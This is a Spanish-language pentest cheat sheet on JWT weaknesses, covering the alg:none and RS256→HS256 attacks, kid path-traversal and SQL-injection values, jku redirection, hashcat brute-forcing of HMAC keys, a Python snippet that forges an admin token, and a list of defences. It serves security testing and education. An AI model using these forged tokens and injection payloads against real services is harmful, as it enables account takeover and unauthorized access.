---
tags: [pentest, web, jwt, autenticacion, owasp]
---

# JWT (JSON Web Token)

 tokens `header.payload.signature` en Base64URL. Si la firma, el algoritmo o la validación fallan, puedes falsificar identidad (p. ej. `admin`). Solo en **lab / scope autorizado**.

## Estructura y decodificación

| Comando | Para qué sirve |
|---|---|
| `echo '<payload_b64>' \| base64 -d` (o `jwt.io`) | Decodifica payload (solo **lectura**, no verifica firma) |
| `python3 -c "import base64;print(base64.urlsafe_b64decode('...=='))"` | Base64URL con padding `=` añadido |
| `jwt_tool <TOKEN>` | Analiza algoritmo, claims y lanza pruebas de vulnerabilidades |
| `jwt_tool <TOKEN> -t -a` | Modo *tweak*: prueba `alg:none`, RS256→HS256, `kid` inyectable, etc. |
| `hashcat -m 16500 token.txt wordlist.txt` | Fuerza bruta de la clave HMAC (**HS256/384/512**) |
| `hashcat -m 16500 -a 3 token.txt '?a?a?a?a?a?a?a?a'` | Brute-force de máscara para clave corta |

## Ataques clásicos (para qué sirve cada uno)

| Ataque | Condición | Payload / comando |
|---|---|---|
| **`alg: none`** | Servidor acepta `none` y no verifica firma | Cambiar header a `{"alg":"none","typ":"JWT"}` y dejar la firma vacía `header.payload.` |
| **RS256 → HS256** | Servidor usa la **clave pública RSA** como secreto HMAC | Firma el token con HS256 usando el `.pem` público como clave |
| **Firma débil (brute-force)** | Secreto HMAC corto o de diccionario | `hashcat -m 16500` con `rockyou.txt` |
| **Secreto filtrado** | Clave en repo, `.env`, JS del front, docs | Reutilizarla para firmar `{"role":"admin"}` |
| **`kid` inyectable** | `kid` se concatena a ruta de archivo o SQL | `kid: "../../../../dev/null"` (firma con archivo vacío), `kid: "key' OR '1'='1"` |
| **`jku` / `x5u` (SSRF)** | Servidor descarga JWKS de una URL del header | Apuntar `jku` a tu servidor con tu propia clave pública |
| **`typ`/`cty` confusion** | Parsers inconsistentes entre proxy y backend | Manipular headers para confundir validación |
| **Falta de `exp` / revocación** | Token nunca caduca o no se puede invalidar | Replay de tokens robados; requiere lista de revocación / rotación |

Generar un token de prueba (lab):

```python
import base64, hmac, hashlib, json
b64 = lambda d: base64.urlsafe_b64encode(json.dumps(d,separators=(',',':')).encode()).rstrip(b'=')
h = b64({"alg":"HS256","typ":"JWT"})
p = b64({"sub":"admin","role":"admin"})
sig = base64.urlsafe_b64encode(hmac.new(b"secret", h+b"."+p, hashlib.sha256).digest()).rstrip(b'=')
print((h+b"."+p+b"."+sig).decode())
```

## Comprobación rápida en Burp / curl

```sh
# sustituir la cookie o el header Authorization y observar si el backend acepta
curl -i -H 'Authorization: Bearer <TOKEN_MODIFICADO>' http://TARGET/api/me
# Borrar el token → comprobar que devuelve 401 (no solo oculta UI)
curl -i http://TARGET/api/me
```

## Defensa

```text
1. Usar librerías maduras; FIJAR el algoritmo esperado en el servidor (allowlist, nunca leer alg del token)
2. Clave HMAC ≥ 256 bits aleatoria o RS256/EdDSA con clave privada protegida
3. Validar siempre iss, aud, exp, nbf, iat y scopes (no solo la firma)
4. No aceptar jku/x5u/kid arbitrarios; JWKS de dominio fijo
5. Rotación de claves, revocación (denylist / short-lived tokens + refresh rotation)
6. Cookie httpOnly + Secure + SameSite para sesiones web
```

Ver [[03-WEB/API Testing|API Testing]], [[24-COMANDS/08 - Contrasenas Hashes y Cracking|Hashcat -m 16500]] y [[22-DEVELOPMENT/16 - Auth Avanzada y Autorizacion|Auth Avanzada]].
